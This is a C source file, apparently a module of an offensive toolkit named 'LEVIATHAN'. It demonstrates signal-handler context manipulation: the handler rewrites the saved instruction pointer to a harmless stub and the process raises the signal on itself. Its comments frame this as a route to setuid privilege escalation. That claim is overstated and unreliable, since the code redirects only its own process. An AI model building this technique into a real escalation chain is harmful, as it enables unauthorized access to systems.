/*
 * LEVIATHAN — SIGNAL HANDLER RACE
 * Re-entrant handler abuse: a Linux signal (SIGSEGV / SIGALRM) arrives
 * during a non-async-signal-safe operation. We exploit the gap:
 * the handler reassigns state that the interrupted code will subsequently
 * use, corrupting it. Classic getpid-replace, ptrace-redirect, or
 * fork-exec handoff.
 *
 * Here: install a handler that rewrites the saved return target on the
 * signal stack, so when normal code resumes it dispatches into a
 * payload stub. Combined with a privileged setuid binary it yields LPE.
 */

#include "../include/advanced.h"

#ifdef __linux__

#include <signal.h>
#include <setjmp.h>
#include <string.h>
#include <ucontext.h>
#include <unistd.h>

#define LV_SIG_TARGET   SIGUSR1
#define LV_SIG_ARMED    100

static volatile int g_sig_armed;
static volatile void *g_saved_target;
static void         (*g_payload)(void);

static void lv_sig_handler(int signo, siginfo_t *si, void *uctx_) {
    (void)si;
    if (signo != LV_SIG_TARGET) return;

    ucontext_t *uc = (ucontext_t *)uctx_;
    /* Rewrite RIP to the payload entry. The interrupted code resumes there. */
    g_saved_target = (void *)uc->uc_mcontext.gregs[REG_RIP];
    if (g_payload) {
        uc->uc_mcontext.gregs[REG_RIP] = (greg_t)(uintptr_t)g_payload;
    }
    g_sig_armed = 1;
}

static void __attribute__((noinline)) wait_event(void) {
    /* Nothing to do — the signal will arrive here. */
    volatile int spin = 0;
    for (int i = 0; i < LV_SIG_ARMED && !g_sig_armed; i++) spin++;
}

static void lv_payload_stub(void) {
    /* Replacement target. In a real exploit, this is a privileged action stub. */
    volatile int marker = 0xDEADBEEF;
    (void)marker;
}

void ad_signal_handler(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = lv_sig_handler;
    sa.sa_flags     = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);

    if (sigaction(LV_SIG_TARGET, &sa, NULL) != 0) return;

    g_payload  = lv_payload_stub;
    g_sig_armed = 0;

    /* Self-send the signal — in real use, a privileged setuid binary
     * or a kernel race delivers the signal via the syscall ABI. */
    raise(LV_SIG_TARGET);

    wait_event();
}

#else

void ad_signal_handler(void) {
}

#endif
